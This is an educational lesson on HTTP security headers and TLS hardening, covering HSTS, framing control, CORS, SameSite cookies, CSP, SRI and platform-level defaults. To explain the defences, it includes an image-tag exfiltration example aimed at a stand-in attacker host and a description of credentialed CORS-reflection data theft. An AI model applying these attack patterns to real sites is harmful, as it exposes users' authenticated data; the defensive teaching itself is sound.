# Security Headers & Transport Hardening — Cheap Fixes, Expensive Ignorance

Response headers are the rare place in security where the cost of the fix and the cost of the ignorance are wildly asymmetric: a handful of lines emitted by your server can shut down clickjacking, downgrade attacks, MIME confusion, and a large fraction of XSS impact — yet that same surface contains a one-character CORS mistake that quietly hands every authenticated response to any site on the internet. This lesson rebuilds the response-header and transport layer as a skill, not a copy-paste ritual.

By the end you will be able to: read and classify every header on a real response; reason about the same-origin policy that everything else tightens or relaxes; roll out HSTS safely; control who may frame your pages; grant CORS access without opening a hole; build a coherent cookie policy that defeats CSRF; engineer a Content-Security-Policy that actually stops XSS; deploy the supporting cast of headers (Referrer-Policy, Permissions-Policy, COOP/COEP/CORP, nosniff, SRI) with a specific attack named for each; reason qualitatively about the TLS floor beneath all of it; and design the whole thing as a platform default rather than a per-app afterthought.

**How to use this lesson:** it climbs in strict dependency order — each level assumes the ones before it. Read straight through once, then use it as a spoken-Q&A reference: ask "why does X matter" or "what's the pitfall with Y" and dig into any level out loud. Nothing here is invented; where the underlying material hedges ("verify against current guidance"), that hedge is preserved rather than replaced with a fabricated specific.

## The 10-Level Map

| Level | Tier | Capability |
|---|---|---|
| 1 | Beginner | Read a response's headers in the network tab; classify each as security-control-or-not |
| 2 | Beginner | Define origin (scheme+host+port); see every header as tightening or relaxing the same-origin wall |
| 3 | Novice | Write and stage-roll-out `Strict-Transport-Security`; understand the first-visit gap |
| 4 | Novice | Stop clickjacking with `frame-ancestors`/`X-Frame-Options`, decided per page |
| 5 | Intermediate | Grant CORS deliberately via allow-list; never reflect origins |
| 6 | Intermediate | Build a full cookie policy (`SameSite`+`Secure`+`HttpOnly`+prefixes) to blunt CSRF |
| 7 | Advanced | Author and roll out a real CSP with nonces/hashes, not `unsafe-inline` |
| 8 | Advanced | Deploy Referrer-Policy, Permissions-Policy, COOP/COEP/CORP, nosniff, and SRI deliberately |
| 9 | Expert | Reason about TLS itself and assemble the full posture as one coherent, staged system |
| 10 | Master | Make the posture a platform default with CI guardrails and exploitability-ranked priorities |

---

## Level 1 — Reading the Response

**Capability:** Open a browser's network tab, read a request's response headers, and know that headers are browser-addressed instructions rather than server-side enforcement — distinct from the body, and only some of them are security controls.

**Cluster:** Headers as browser instructions; seeing them in the network tab.

**Teaching**

Picture a shipped package with a label on the outside: "Fragile. This side up." The sender has no further control once it ships — the label is a request to whoever holds the box next. HTTP response headers are exactly that label. Your server sends a status line, then a block of `Name: Value` header lines, then a blank line, then the body. The headers are instructions about the body that follows: how to parse it, how long to cache it, whether to restrict how it can be loaded or embedded.

The crucial model: **these headers are advisory to the browser and enforced by the browser.** The server's only lever is emitting the header; everything after that — parsing it, deciding whether to honor it — happens inside the browser, entirely outside the server's control. A cooperating modern browser genuinely refuses to do what an `X-Frame-Options: DENY` forbids. But `curl`, a server-to-server call, or any non-browser client receives the exact same header and does whatever it was going to do anyway — the header is decoration to it. This is not a bug; it's simply what these headers are. They are a distributed governance agreement between server operators and browser vendors, and they protect *browser-mediated* attacks (XSS, clickjacking, CSRF) precisely because those attacks require a real user in a real browser being manipulated. They do nothing against someone hitting your API directly.

Two consequences follow immediately, and they recur throughout this entire lesson. First, **security headers do not replace server-side input validation or output encoding.** A CSP that blocks inline scripts does nothing when an attacker submits `<script>` in a form field — CSP only matters later, when that payload gets echoed into an HTML response and a browser tries to execute it. The primary XSS defense is *contextual output encoding* — escaping untrusted data for the exact context (HTML body, attribute, JS string, URL) so the browser treats it as data, not code. CSP is the backstop for when encoding fails, never a substitute. Second, **headers defend browser-mediated attacks, not direct API abuse.** Rate limiting, authentication, and input validation still have to live on the server, independent of any header.

Practically, sort headers on a spectrum from purely informational (`Date`, `Server`) through advisory-but-well-supported (`X-Frame-Options`) to consistently enforced by the modern browser ecosystem (`Strict-Transport-Security`). A rough test for "is this a security header": if removing it would make an active attack easier against a real user in a real browser, it's a security header; if it would just change caching or content negotiation, it's plumbing.

**Prove it:** Open one site you work on in the network tab, pick the main document response, and write down every response header it sends. Mark which ones you believe are security controls and write a one-sentence guess at what each does — you will correct these guesses as you climb.

---

## Level 2 — The Same-Origin Backdrop

**Capability:** Define an origin precisely (scheme+host+port); explain the same-origin policy as the browser's default wall; see every later header as either tightening or deliberately relaxing that wall.

**Cluster:** Origin as scheme+host+port; the wall every header tightens or relaxes.

**Teaching**

Picture a locked apartment building: no tenant can enter another's unit without a key, and this isn't a feature anyone switched on — it's the building's foundation. The browser is that building. The **same-origin policy (SOP)** is the default lock: script running on one origin cannot freely read responses from a different origin.

An **origin** is a precise triple — scheme (http/https), host (exact domain), port — and all three must match for two URLs to share an origin. `https://app.example.com` and `https://api.example.com` are different origins (host differs). `http://` and `https://` versions of the same host are different origins (scheme differs). `https://example.com` and `https://example.com:8443` are different (port differs). A subdomain is *not* an exception — `api.example.com` is a wholly separate origin from `example.com`. This triple is the single most load-bearing concept in browser security, and nearly every header on this ladder is either reinforcing it or carefully punching a hole through it.

What the SOP actually blocks: script on `evil-site.com` can cause the browser to *send* a request to `mail.example.com` — cookies ride along automatically — but the browser will not let that script *read* the response. The request happens; the read is blocked. This distinction matters enormously: it's why CSRF still works despite the SOP (the attacker doesn't need to read the response, just cause the side effect) and why the SOP doesn't stop embedding (images, scripts, iframes load cross-origin by default; reading their *contents* programmatically is what's blocked). A middle state, the **opaque response**, shows up when a cross-origin fetch completes but the browser withholds the body from the requesting script — the request reached the server and had side effects, but the attacker can't see the payload.

Now sort every header you'll learn by its relationship to this wall: headers that **tighten** it (CSP's `frame-ancestors`, `X-Frame-Options` — restricting who may embed you, beyond the SOP's silence on framing); headers that **deliberately relax** it (CORS's `Access-Control-Allow-Origin` — the server explicitly handing a specific origin a key); and headers that **govern what crosses it** even when a request is already permitted (`SameSite` on cookies — controlling what credentials ride along). Every attack this ladder defends against shares one premise: the attacker controls a page running in the victim's browser, alongside the victim's real session, and the question is always "what can the attacker's origin make the victim's browser do to *your* origin?" Also worth internalizing early: "site" (roughly the registrable domain) is a broader, different concept than "origin" — `app.example.com` and `api.example.com` are different origins but the *same site*. `SameSite` cookies reason about the site boundary; the SOP reasons about the origin boundary. Conflating them causes real bugs later.

**Prove it:** Write down five URL pairs and decide for each whether they share an origin, naming which of scheme/host/port differs. Then, for one application you know, sketch every other origin it legitimately needs to talk to (API host, CDN, auth domain) — this becomes your map for CORS later.

---

## Level 3 — HSTS and the HTTPS Floor

**Capability:** Explain why plaintext HTTP is fatal, write `Strict-Transport-Security` correctly, and stage a rollout that respects the operational risk of a long `max-age`.

**Cluster:** Why plaintext HTTP is fatal; committing the browser to HTTPS with Strict-Transport-Security.

**Teaching**

HTTPS is not one checklist item — it's the floor everything else stands on. Over plaintext HTTP, any network-positioned attacker (hostile Wi-Fi, compromised router) can read every byte, including session cookies, and rewrite responses in flight. The genuinely devastating attack is **SSL stripping / downgrade**: the user types `example.com`, the browser sends a plain HTTP request first, and the attacker intercepts *that* request — forwarding it to the real server over HTTPS, but relaying a plain HTTP response back to the victim. The server's own redirect to HTTPS never reaches the user. The attacker sits in a fully decrypted channel and neither side notices.

`Strict-Transport-Security` (HSTS) closes this. After the browser receives a valid HTTPS response carrying the header, it writes a local commitment: "for this host, refuse plaintext and silently upgrade any `http://` attempt to `https://` for `max-age` seconds." No plaintext request is ever sent again while that entry is live, so the attacker never gets an opening move. `includeSubDomains` extends this promise to every subdomain — powerful, but all-or-nothing: if even one subdomain can't serve HTTPS, it becomes unreachable. `preload` is a separate, heavier commitment: submission to a maintained list baked directly into browser binaries, so even the very first visit (before any HSTS header has ever been seen) is protected. This closes HSTS's one structural gap — **the first-visit problem**: HSTS only takes effect *after* a browser has already seen a valid HTTPS response with the header, so a brand-new visitor's very first plaintext request is exactly as vulnerable as if HSTS didn't exist at all.

The reason this rung demands respect: HSTS is one of the few header decisions that's genuinely hard to reverse. A long `max-age` is a promise the browser keeps even after you discover a misconfigured subdomain — you've effectively taken it offline for returning visitors until the timer runs out, and preload removal is far slower (a domain removed from the list still ships to users on older browser installs for a year or more as browser releases propagate). So the discipline is staged: verify HTTPS is solid and mixed-content-free everywhere, deploy a short `max-age` (minutes to hours) and watch, lengthen after a clean soak, audit every subdomain explicitly before adding `includeSubDomains`, and treat preload as a deliberate, documented, hard-to-reverse final decision — not a default.

A quiet threat to the whole posture: **mixed content** — an HTTPS page loading some subresources (scripts, images, stylesheets) over plain HTTP. Active mixed content (scripts) can be intercepted and rewritten by a network attacker even on an otherwise-HSTS-protected page, so a mixed-content audit is a precondition, not an afterthought, before lengthening `max-age`.

**Prove it:** Write a staged HSTS rollout plan for one real site — initial short `max-age`, the checks before lengthening (every subdomain on HTTPS, no mixed content), the conditions for `includeSubDomains`, and the preload decision with its rollback cost stated. State the first-visit gap in one sentence and how preload addresses it.

---

## Level 4 — Clickjacking and Framing Control

**Capability:** Explain clickjacking, and decide per-page whether it should be frameable at all, writing the correct `frame-ancestors` (and, where kept, `X-Frame-Options`) value.

**Cluster:** Invisible-iframe overlay attacks; X-Frame-Options vs CSP frame-ancestors.

**Teaching**

Clickjacking is a shell game run in a browser tab. The attacker builds a decoy page ("Click here to claim your prize") and stacks your *real*, authenticated page beneath it in an invisible iframe (`opacity: 0`, precisely positioned so your "Confirm Transfer" button sits exactly under their "Claim Now" button). The victim's click lands where their cursor is — on the attacker's decoy visually, but on your real control mechanically. Their honest click, on their own authenticated session, executes an action they never intended. No credential theft, no injection — just misdirected clicks. By default, browsers let any page frame any other page; embedding is opt-out, not opt-in, which is a historical accident that leaves every application exposed unless it explicitly objects.

`X-Frame-Options` is the original, blunt control: `DENY` (nobody may frame this page, ever) or `SAMEORIGIN` (only your own origin may). No allow-list syntax exists. Its modern, more expressive successor is the CSP directive **`frame-ancestors`** — note it lives *inside* the `Content-Security-Policy` header value, not as its own header name (a common source of confusion). `frame-ancestors 'none'` maps to DENY; `'self'` maps to SAMEORIGIN; but you can also name an explicit allow-list of embedding origins (`frame-ancestors 'self' https://partner.example`), something `X-Frame-Options` structurally cannot express. Where both are sent, modern CSP-aware browsers treat `frame-ancestors` as authoritative and ignore `X-Frame-Options`; older browsers fall back to `X-Frame-Options`. The safe pattern for backward compatibility is sending both, expressing the *same* intent, so old and new browsers agree.

The judgment is per-page, not a single global flag. Bucket every page by the consequence of a hijacked click: pages that perform state-changing, high-stakes actions (login, payment confirmation, OAuth consent, account deletion) get `frame-ancestors 'none'` — there's no legitimate reason for any foreign origin to embed them. Pages your own app legitimately splits across frames get `'self'`. Pages your product deliberately sells as embeddable (a booking widget, a maps widget) get a named-partner allow-list — CSP-only, since `X-Frame-Options` can't express it. Rare, read-only, public-embed content (a media player with no session actions) might reasonably use `frame-ancestors *`, accepting that anyone can frame it because there's nothing sensitive to steal a click on. When in doubt, default to never-framed — loosening later is easy; discovering a breach after the fact is not.

**Prove it:** For one application, bucket its pages into "must never be framed," "frameable only by us," and "intentionally embeddable by named partners." Write the exact `frame-ancestors` (and `X-Frame-Options` where kept) value for each bucket, and name one state-changing page where clickjacking would be most damaging.

---

## Level 5 — CORS Without Opening a Hole

**Capability:** Explain CORS as a deliberate relaxation (not a security feature you "add"), trace the preflight mechanism, and identify — and never write — the origin-reflection catastrophe.

**Cluster:** CORS as a deliberate relaxation; preflight mechanics; the credentialed-reflection catastrophe.

**Teaching**

Before CORS enters the picture at all: a missing or restrictive `Access-Control-Allow-Origin` is not a bug — it's the safe default the SOP already provides. CORS is the mechanism by which *your server* deliberately grants a specific other origin permission to read your responses. Every CORS header you emit is security *spent*, not gained — a hotel manager cutting a specific key card for a specific guest to a specific door, a deliberate, narrow, reviewed expenditure, never a blanket policy.

The response headers: **`Access-Control-Allow-Origin`** names exactly one permitted origin (or the wildcard `*`, or is simply absent). **`Access-Control-Allow-Credentials: true`** is the escalation switch — it permits cookies and auth headers to ride along and be exposed to the reading script. The spec makes the combination of wildcard-with-credentials a hard-forbidden state that browsers refuse to honor. `Access-Control-Allow-Methods`/`-Allow-Headers`/`-Max-Age` govern what's permitted and how long a check can be cached. Not every cross-origin request triggers browser mediation the same way: **simple requests** (GET/HEAD/POST with a limited content-type and no custom headers) proceed directly; anything else — a `PUT`, a JSON `POST`, a custom `Authorization` header — triggers a **preflight**: the browser sends an `OPTIONS` request carrying `Access-Control-Request-Method`/`-Headers`, and only proceeds with the real request if the server's preflight response permits it. Critically, simple requests still send cookies and skip the preflight — this is the exact gap that CSRF (level 6) exploits, since CORS controls *reading* responses, not *sending* requests.

The catastrophe, in one line: a server reads the incoming `Origin` header and reflects it verbatim into `Access-Control-Allow-Origin`, while also sending `Access-Control-Allow-Credentials: true`. This tells every browser that *any* website may make credentialed requests to your API and read the authenticated response. The exploit is mechanical and requires no special access: a victim visits an attacker's page, its script does `fetch("https://your-api/...", {credentials: "include"})`, the browser attaches the victim's real session cookie, your server reflects the attacker's origin back, the browser sees a "match," and hands the authenticated data straight to the attacker's script — silently, with no prompts. The spec forbids wildcard+credentials specifically because this pattern is so dangerous, but it cannot ban server logic that *dynamically manufactures* a specific-looking origin via reflection — browsers have no way to distinguish an honest allow-list hit from a blindly copied header. That validation responsibility is entirely the server's.

Two specific failure variants deserve names: allowing the **`null` origin** (sent by sandboxed iframes, `file://` pages — attackers can trigger it deliberately, so it should never appear in any allow-list), and **substring/suffix matching** (`origin.endsWith("example.com")` also matches attacker-registered `evil-example.com`; a substring check on `example.com` also matches `notexample.com.evil.com`). The correct implementation is always: normalize, then compare with strict equality against a hard-coded allow-list, returning the matched value (never the raw input) or nothing at all. Always pair conditional `Access-Control-Allow-Origin` with `Vary: Origin`, or a shared cache may serve one origin's permitted response to a different, unpermitted origin.

**Prove it:** Take one API called cross-origin by real browsers and write its CORS policy — the explicit allow-list, whether credentials are needed and why, allowed methods/headers, and the exact-match validation logic. Then write the one-line misconfiguration that would exfiltrate data and explain in two sentences how an attacker would abuse it.

---

## Level 6 — SameSite Cookies and CSRF

**Capability:** Explain CSRF as an abuse of automatic cookie attachment, set `SameSite` correctly, and assemble a full, coherent cookie-attribute policy — knowing when SameSite alone isn't enough.

**Cluster:** Cross-site request forgery; the SameSite attribute; a coherent cookie-attribute policy.

**Teaching**

The browser attaches cookies to a request based on its **destination**, not its **origin** — this is **ambient authority**, and CSRF is what happens when an attacker exploits it. If you're logged into your bank and then visit an attacker's page, a hidden form or auto-firing request the attacker's page sends to the bank rides along with your bank cookies attached automatically. The bank sees a fully authenticated request and honors it. The attacker never steals your cookie or your password — they just borrow the browser's willingness to attach it.

`SameSite` attacks the problem at its root by telling the browser to withhold the cookie based on where the request is *coming from*, not just where it's going. **`Strict`** never sends the cookie cross-site, period — including a user clicking an external link into your site; strongest CSRF protection, real navigation friction (arriving from an email link lands the user logged out). **`Lax`** — now the modern browser default when unspecified — sends the cookie on top-level *navigations* (GET, address bar changes) but not on cross-site POST/fetch/XHR/image loads/iframes; this quietly defeats most real-world CSRF (which relies on state-changing POSTs) while preserving ordinary link-clicking. **`None`** sends the cookie on every request including cross-site ones, and the browser *requires* it to be paired with `Secure` — used deliberately for cookies that must travel cross-site (embedded widgets, SSO redirects). Setting `SameSite` explicitly (rather than relying on the browser default) is strictly better, because a future browser changing its default can't silently alter your declared security contract.

`SameSite` doesn't stand alone — it's the strong center of a full cookie policy. **`Secure`** restricts the cookie to HTTPS transmission only (ties directly to level 3: without a sound transport floor, `Secure` is undermined). **`HttpOnly`** blocks client-side JavaScript from reading the cookie via `document.cookie` — this doesn't stop CSRF (which never needs to *read* the cookie) but is the critical defense against the complementary threat: a successful XSS injection (level 7) stealing the session token outright. **`Path`** scopes which URL prefixes get the cookie — a coarse tool, not a security boundary. The **`__Host-`** and **`__Secure-`** name prefixes are browser-enforced naming conventions: `__Host-` requires `Secure`, no explicit `Domain`, and `Path=/`, binding the cookie to the exact host and closing a subdomain "cookie tossing" overwrite vector where a compromised or less-trusted subdomain forges a cookie that shadows your legitimate one; `__Secure-` is the lighter version requiring just `Secure`.

`SameSite` is a strong, structural, cheap layer — but a mature policy names its limits honestly: older browsers without SameSite support are unprotected; `Lax` still permits GET-based state changes (which shouldn't exist, but sometimes do); same-site-but-different-subdomain attacks aren't blocked (both subdomains share a "site"); and open redirectors on your own domain can sometimes undermine the navigation-boundary assumption entirely. For genuinely high-consequence endpoints (password change, fund transfer, account deletion), layer an **anti-CSRF token** on top: an unpredictable, server-generated, per-session value embedded in the page and validated on submission. A cross-origin attacker cannot *read* your page (the SOP blocks that), so they cannot learn the token to forge a valid request — this defense doesn't depend on browser SameSite enforcement at all, making it a genuinely structural backstop rather than a compensating one.

**Prove it:** Write the full cookie-attribute policy for one application's session cookie — chosen `SameSite` value with justification, plus `Secure`, `HttpOnly`, `Path`/prefix decisions, each mapped to what it defends against. Name one state-changing endpoint that gets an anti-CSRF token on top of SameSite, and say why SameSite alone is insufficient there.

---

## Level 7 — Engineering a Real CSP

**Capability:** Author a Content-Security-Policy that meaningfully reduces XSS blast radius, replace `'unsafe-inline'` with nonces or hashes, and roll it out safely via report-only mode.

**Cluster:** Source-list directives; killing 'unsafe-inline' with nonces/hashes; report-only rollout.

**Teaching**

CSP is a bouncer standing at the microphone, not at the front door. The front door — contextual output encoding — is still the *primary* XSS defense; CSP accepts that despite everything, an injected script sometimes gets into the room, and its job is to stop that script from ever reaching execution. Even if attacker-controlled markup lands in the DOM, the browser checks each script/style/connection attempt against your policy before executing it, and refuses anything not on the list.

A CSP header is a semicolon-separated list of **directives**, each governing one resource type via a **source list**. `default-src` is the fallback for anything not more specifically governed — set it to `'self'` as your starting floor. `script-src` is the single most security-critical directive, governing `<script src>` tags, inline blocks, inline event handlers, and `javascript:` URIs. `style-src` governs stylesheets (lower stakes than script, but CSS injection can still exfiltrate data via timing channels or spoof UI). `img-src` and `connect-src` are frequently underappreciated: even with a tight `script-src`, an executing script can still exfiltrate via an `<img src="https://attacker.com/steal?...">` if `img-src` is permissive, or via `fetch()`/XHR/WebSocket if `connect-src` is permissive — a tight `connect-src` limits where harvested data can be *sent*, independent of how execution happened. `base-uri` and `form-action` close two injection side-channels that `script-src` alone misses: an injected `<base>` tag can redirect all relative URLs through an attacker's server, and an injected `<form>` can redirect submitted credentials elsewhere. `frame-ancestors` (level 4) also lives here.

The two values that quietly defeat the entire purpose: **`'unsafe-inline'`** re-permits exactly the inline script CSP exists to block — a policy containing it in `script-src` stops nothing about injected `<script>` tags or `onclick` handlers, no matter how good the rest of the policy looks to a scanner. **`'unsafe-eval'`** re-permits `eval()`/`new Function()`/similar dynamic-code-from-string patterns. Both usually exist because legitimate legacy inline code broke when CSP was first attempted, and the easy fix was permitting the exact hole rather than closing it — this is security theater in one of its purest forms: a header present in the response, a scanner showing green, and zero actual protection against the attack it claims to stop.

The real engineering solution for legitimate inline script is the **nonce**: a cryptographically random token generated *fresh on every single HTTP response* (not per session, not per deploy), placed both in the CSP header (`script-src 'nonce-abc123'`) and as an attribute on each permitted inline `<script nonce="abc123">`. An attacker injecting a script has no way to know the current response's nonce, so their payload is blocked while your legitimate scripts, which carry the real nonce, run. Reusing a static nonce across responses collapses the entire guarantee — an attacker who's ever seen one response has the value forever. **Hashes** work for fixed, static inline content: precompute the SHA-256/384/512 hash of the exact script text and list it in the policy; the browser computes and compares. **`strict-dynamic`** lets already-nonce/hash-trusted scripts load further scripts dynamically without each of those needing its own explicit allow-list entry — this makes nonce-based CSP practical on modern apps with dynamic imports, and in supporting browsers it deprioritizes host-based allow-lists entirely in favor of the nonce/hash trust chain (which also mitigates the risk of "script gadget" attacks against overly broad CDN host allow-lists).

Deployment is a discipline, not a one-liner: start in **`Content-Security-Policy-Report-Only`** mode with a reporting endpoint — the browser evaluates the policy and sends violation reports without blocking anything, revealing your app's real resource-loading shape (every inline handler, every third-party widget) before you risk breaking production. Iterate: replace `'unsafe-inline'` with nonces, narrow broad host allow-lists to specific paths, watch reports until only extension noise or genuine attack probes remain, then flip to enforcing — while keeping a parallel report-only header for the *next* tightening iteration.

**Prove it:** Author a starting CSP for one real page with each directive's purpose documented, then write the report-only rollout plan — reporting endpoint, what to watch for, steps to replace `'unsafe-inline'` with nonces and narrow source lists before enforcing. Review one existing CSP (yours or public) and list precisely what it does and does not prevent.

---

## Level 8 — The Supporting Cast and Subresource Integrity

**Capability:** Deploy Referrer-Policy, Permissions-Policy, the COOP/COEP/CORP family, and nosniff deliberately — each justified by a specific attack — and pin third-party assets with SRI.

**Cluster:** Referrer-Policy, Permissions-Policy, the COOP/COEP/CORP family, nosniff, and SRI hashes for third-party assets.

**Teaching**

These are the supporting scenes an attacker depends on even when the headline attack (XSS, clickjacking, credential theft) isn't in play. Each one erases one specific enabling condition, and the skill is deploying them because you can name the exact attack each stops — not because a "recommended headers" gist told you to.

**`Referrer-Policy`** controls how much of the current URL leaks into the `Referer` header sent to whatever the page navigates to or loads resources from. A URL like `.../reset-password?token=abc123` handed in full to every third-party analytics script or CDN font request is a real leak, not a theoretical one. The spectrum runs from `unsafe-url` (always send everything — the name is a warning) through the modern default `strict-origin-when-cross-origin` (full URL within your own origin, bare origin only when crossing to a third party) to `no-referrer` (send nothing, ever). Most apps land on `strict-origin-when-cross-origin`; apps with genuinely sensitive query-string tokens should go tighter, even accepting the loss of same-origin analytics granularity.

**`Permissions-Policy`** switches off browser capabilities (camera, microphone, geolocation, payment, and others) your app doesn't use, at the HTTP level — denying `camera=(), microphone=(), geolocation=()` means *no* code, yours or injected, can invoke those APIs, full stop. This doesn't prevent XSS, but it raises its cost dramatically: injected script hoping to silently record audio finds the browser refuses before any permission dialog even appears. Aim for at least three deliberate denials on any non-trivial app.

**COOP/COEP/CORP** are a coordinated family, each governing a different cross-origin surface. **CORP** (`Cross-Origin-Resource-Policy`) is set on a *resource* (image, API response, font) to declare who may embed or fetch it — without it, an attacker page can embed your resource and probe load-versus-error behavior to infer facts like login state. **COOP** (`Cross-Origin-Opener-Policy: same-origin`) isolates your document's browsing-context group so a cross-origin page that opens you via `window.open` can't hold a live reference and probe your window object — deployable today with no third-party coordination needed. **COEP** (`Cross-Origin-Embedder-Policy: require-corp`) requires every cross-origin subresource *you* load to explicitly opt in via CORP or CORS — this is the one requiring real coordination, since third-party widgets/analytics/CDNs must cooperate, which is why COEP is often a goal-state rather than an immediate deploy. COOP+COEP together achieve **cross-origin isolation**, unlocking powerful, side-channel-sensitive features like `SharedArrayBuffer`.

**`X-Content-Type-Options: nosniff`** stops the browser from guessing a resource's real type from its bytes when the declared `Content-Type` looks wrong or is missing — the classic exploit is an uploaded file with valid image header bytes but embedded HTML/script, served as `image/png`, that an unprotected browser might "helpfully" re-interpret and execute as HTML. `nosniff` has exactly one meaningful value and no configuration, but it has a precondition: your server must already send *correct* content types everywhere, or `nosniff` will just as rigidly enforce the wrong type and break legitimate resources.

**Subresource Integrity (SRI)** addresses trust in third-party assets you don't control — a CDN-hosted script or stylesheet. Rather than trusting the host indefinitely, you pin the exact expected cryptographic hash as an `integrity="sha384-..."` attribute; the browser computes the fetched file's hash and refuses to execute it on any mismatch, defeating a compromised or swapped CDN file. Two real limits: SRI on a cross-origin resource requires the CDN to serve CORS (`crossorigin="anonymous"` plus an `Access-Control-Allow-Origin` from the CDN — the browser needs to *read* the bytes to hash them, and cross-origin reads without CORS are opaque), and SRI pins one exact version — a legitimate library upgrade requires regenerating the hash in the same change, or you'll ship a broken page.

Also worth naming: a few headers on older checklists (`X-XSS-Protection`, `Expect-CT`) are effectively no-ops on current major browsers. Including them isn't harmful, but it's noise that gives false confidence — know, and document, why each header you ship is actually doing work.

**Prove it:** Produce a supporting-headers sheet for one application: the chosen Referrer-Policy and what it stops leaking; a Permissions-Policy disabling at least three unused features; a note on whether COOP/COEP/CORP apply and why; the nosniff + correct-Content-Type rule. Add SRI hashes to one third-party `<script>` tag and write two sentences on what SRI protects against and one limit it has.

---

## Level 9 — Transport and the Full Header Posture

**Capability:** Reason qualitatively about what TLS provides beneath the headers, and assemble the complete response-header set and transport configuration as one coherent, staged, mutually reinforcing posture.

**Cluster:** What TLS actually provides; certificate and version/cipher reasoning; assembling the whole posture as one coherent set.

**Teaching**

A magnificent vault door mounted in a drywall wall is worthless. Every header on this ladder is a vault door; TLS is the wall. If the transport underneath is unsound, headers can be stripped, injected, or simply never delivered before the browser ever gets to enforce anything.

TLS provides exactly three guarantees, and it's worth being precise about each. **Confidentiality**: the conversation is encrypted, so an intercepting attacker sees ciphertext, not your headers and body. **Integrity**: tampering in transit is detectable — an attacker on the path cannot silently modify a response body or strip a security header without the connection failing. **Server identity**: the certificate, validated up a **chain of trust** to a **certificate authority** the browser already trusts, proves you're talking to the real host and not an impostor — without this guarantee, the other two are worthless, because you could have a perfectly encrypted conversation with the wrong server entirely.

You should be able to reason *qualitatively* here without inventing specifics: newer **protocol versions** and modern **cipher suite** categories (offering forward secrecy — a future key compromise doesn't retroactively decrypt past sessions) are preferred over legacy ones, and the exact current minimum shifts over time and must be verified against current authoritative guidance rather than memorized. **Certificate lifetime and renewal** matter operationally more than cryptographically — short lifetimes limit compromise windows but raise the stakes of a missed renewal, which is why **certificate automation** (issuance and renewal via something like the ACME protocol) is not optional polish but the only reliable defense against a self-inflicted expiry outage. **Revocation** (declaring a certificate invalid before expiry, checked via mechanisms like OCSP) matters when a private key is known-compromised.

The dependency chain runs in one direction, and tracing it through headers you already know makes the point concrete: HSTS is only ever stored after a *successful* HTTPS response, so weak transport that allows a downgrade defeats HSTS at the exact moment it matters most. The `Secure` cookie flag assumes the channel it's protecting is actually sound. CORS and CSP are both browser-side mechanisms — if the attacker has already intercepted and rewritten the response in transit, the header they were relying on to enforce policy may never have arrived intact. Transport soundness is the floor; nothing above it functions if the floor gives way.

The expert deliverable is synthesis, not more header knowledge: assembling the transport stance, the session-protection layer (`Secure`/`SameSite`/`HttpOnly`/prefixes), content isolation (CSP/framing/nosniff/SRI), cross-origin governance (CORS/COOP/COEP/CORP/Referrer-Policy), and surface reduction (Permissions-Policy) as one system where each layer explicitly assumes the layer beneath it is sound, and staging every rollout (report-only before enforcing, short `max-age` before long) rather than flipping everything to enforcing at once. Equally expert: a named, honest **residual-risk** section. Claiming a posture "covers" a class of risk it doesn't is itself a form of security theater — name the first-visit HSTS gap, name that SameSite=Lax still permits top-level GET navigation, name that all of this protects browser-mediated sessions and does nothing for a non-browser attacker hitting your API directly.

**Prove it:** Write a one-page posture document for one application: the transport stance (HTTPS everywhere, certificate automation, a qualitative note on preferring modern protocol/cipher categories with a pointer to verify current specifics), the full ordered header set with values, how the pieces reinforce each other, the staged rollout sequence, and a residual-risk section naming what the posture still doesn't cover.

---

## Level 10 — Designing the Header Posture as a Platform Default

**Capability:** Treat the posture as a property of the platform rather than each application's individual burden, with CI guardrails, a reviewed-exception process, and prioritization by real exploitability rather than scanner color.

**Cluster:** Secure headers and TLS as an inherited platform default; CI/scanning guardrails; prioritizing by real exploitability.

**Teaching**

A hotel latch that catches automatically as the door swings shut beats a laminated card telling every guest to remember to lock up. If every service must remember to emit the right CSP, set HSTS, and lock down CORS, then statistically one will forget — and the forgotten one is the breach. The master-level move is architectural: emit secure defaults from a **shared emitting layer** — a reverse proxy, API gateway, CDN edge, or (weaker, since it requires adoption) shared framework middleware — that every service inherits automatically, performing **TLS termination** with centrally managed settings and injecting the baseline headers before a response ever leaves the platform. New services are born secure; a *deviation* becomes the conspicuous, reviewed act rather than the silent, forgotten omission.

A sensible platform-default set, absent any per-service action: HSTS calibrated to your rollout stage; a baseline CSP (potentially report-only at first, hardening over time); `X-Content-Type-Options: nosniff` (essentially no downside, ever); a sensible `Referrer-Policy`; `frame-ancestors 'none'`/`X-Frame-Options: DENY` as the default with framing as an opt-in exception; `Permissions-Policy` denying unused features; and, critically, **no CORS headers emitted by default at all** — absence here isn't an oversight, it's the correct baseline, since the same-origin policy already applies.

The **reviewed-exception process** is what makes the inversion work without teams simply routing around an inflexible shared layer: a service needing looser CORS, framing, or CSP submits a documented, reviewed change — naming the specific header, the specific value, the attack model justifying the deviation, and an owner — rather than silently deviating. This is not bureaucracy for its own sake; a visible, auditable exception is one someone will eventually notice was granted "temporarily" three years ago and never revisited, whereas a silent one never gets revisited at all.

Defaults need guardrails, not just good intentions. **Header-presence checks** in CI hit a real deployed endpoint and assert the expected headers are actually there, failing the deploy if not. **CSP linting** flags `unsafe-inline`/`unsafe-eval` without an accompanying nonce/hash strategy, missing `default-src`, or wildcard source lists. **CORS linting** mechanically detects the single most dangerous, single most mechanically-detectable misconfiguration: `Access-Control-Allow-Credentials: true` paired with an `Access-Control-Allow-Origin` that looks reflected rather than statically allow-listed. **Certificate automation** removes humans from the renewal loop entirely — a monitoring alert on approaching expiry is a backstop, not the primary mechanism. **External security scanning** periodically re-probes live endpoints to catch anything that slipped through CI or was deployed outside the normal path.

Operationally, CSP **violation reports** need a real triage cadence, not an unopened inbox. A report-only violation asks "would enforcing this break real users?" — investigate and fix before flipping to enforce. An *enforcing*-mode violation asks a sharper question: is this a real attack being correctly blocked, or is it your own policy that's broken and hurting real users? A spike against your own CDN domain right after a deploy is very likely the latter; a spike against an unfamiliar external domain nobody added deliberately might be the former — don't allow-list it reflexively.

Finally, prioritize by **exploitability × blast radius**, not scanner severity color. Scanner color treats a missing informational header and a live credentialed-CORS reflection as equally "medium" when they are not remotely comparable in real-world risk — one requires no special attacker access and can exfiltrate every authenticated user's data; the other changes nothing an attacker can actually do today. This same discipline demands the master be able to say, out loud and in writing, "this control would be theater here" and *not* add it — `X-Frame-Options: DENY` on a JSON API endpoint protects nothing a JSON response could ever be clickjacked into revealing. A posture design memo's residual-risk section should be able to name a **deliberately omitted control** and the reasoning behind skipping it, distinct from "we forgot" or "it's on the backlog" — that distinction between honest, ranked risk acceptance and mere neglect is what separates engineering judgment from a compliance checklist.

